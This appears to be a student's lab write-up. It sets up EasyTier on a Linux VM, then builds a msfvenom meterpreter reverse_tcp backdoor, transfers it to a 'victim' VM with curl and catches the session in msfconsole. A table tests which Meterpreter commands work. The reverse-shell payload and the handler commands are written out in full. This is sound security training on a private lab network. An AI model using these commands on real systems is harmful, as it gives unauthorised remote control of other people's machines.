# Prep Setting up EasyTier

**Download from the EasyTier Github releases page 

Download this zip file onto your Linux VM 
https://github.com/EasyTier/EasyTier/releases/download/v2.7.0/easytier-linux-x86_64-v2.7.0.zip

Unzip: 
```
cd ~/Downloads
unzip easytier-linux-x86_64-v2.7.0.zip
```
Move needed files to correct directory: 
```
sudo mkdir -p /opt/easytier
sudo mv easytier-core easytier-cli /opt/easytier
```
Get your service file from: https://tinyurl.com/vk3daf49 

Copy it to systemd: 
```
cp ~/Downloads/first.last-easytier.service /etc/systemd/system/easytier.service
```
Reload systemd and start Easytier: 
```
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
sudo systemctl status easytier.service
```
Verify Easytier works: 
```
sudo /opt/easytier/easytier-cli peer
```
Expected output: 


You should now be able to SSH to your machine

<img width="987" height="227" alt="image" src="https://github.com/user-attachments/assets/ecc7a3ce-cbdf-4d66-a891-35b2cb955322" />

---

# Task 1 Backdoor an application 

Creating the package, on our linux box we are going to use MSF venom 

```
# The Windows lab used -f exe. On Linux, use -f elf.
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=C2_PORT -f elf -o backdoor
```
- I will be using 12443

<img width="1036" height="172" alt="image" src="https://github.com/user-attachments/assets/2b2982a2-954a-4dec-9eae-bb3f322e6513" />


**Now you can start up your python server and transfer it to your SSH VM**

```
python3 -m uploadserver 8000
```

### Then SSH into your victim VM 
```
ssh bthomas@192.169.77.50
```

### Now we need to curl over our backdoor msfvenom that we created 

```
curl http://192.168.77.60:8000/~/Desktop -o backdoor
```
<img width="817" height="90" alt="image" src="https://github.com/user-attachments/assets/880bdaa1-0421-49a5-964e-3060deac393a" />
<img width="772" height="185" alt="image" src="https://github.com/user-attachments/assets/dea90a9f-21cc-43f1-b5d0-f309efddf5ef" />

### Now run the msfvenom backdoor while we have a Meterpreter session up and running waiting to catch it
```
msfconsole -q 
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.77.60
set LPORT 12443
exploit -j 
```
<img width="810" height="281" alt="image" src="https://github.com/user-attachments/assets/1e44490b-6c45-48f5-91b1-eb8902ee548e" />

### Then on our victim we are going to run backdoor to create a session 

<img width="842" height="255" alt="image" src="https://github.com/user-attachments/assets/7fe10ded-1c7b-4251-b323-8025b98aebfe" />

## Command Cross Over 

Enter your Meterpreter 
```
sessions -i 1
```

|Meterpreter Command| Worked in Linux? (Y/N)| Notes|
|-|-|-|
|`getuid`|Y|
<img width="265" height="38" alt="image" src="https://github.com/user-attachments/assets/d5aa3b11-71e8-4186-a774-3c1f31c3fa7d" />|
|`sysinfo`|Y|
<img width="520" height="118" alt="image" src="https://github.com/user-attachments/assets/77007e5d-5f57-4e3a-99bc-a93aa247f725" />|
|`getprivis`|N|
<img width="815" height="52" alt="image" src="https://github.com/user-attachments/assets/dbb73a07-d1c6-4b1e-8367-074d475eaf4c" />|
|'ps'|Y|
<img width="642" height="337" alt="image" src="https://github.com/user-attachments/assets/cb3d9a13-d35d-4976-9903-f9a0f02acaea" />|
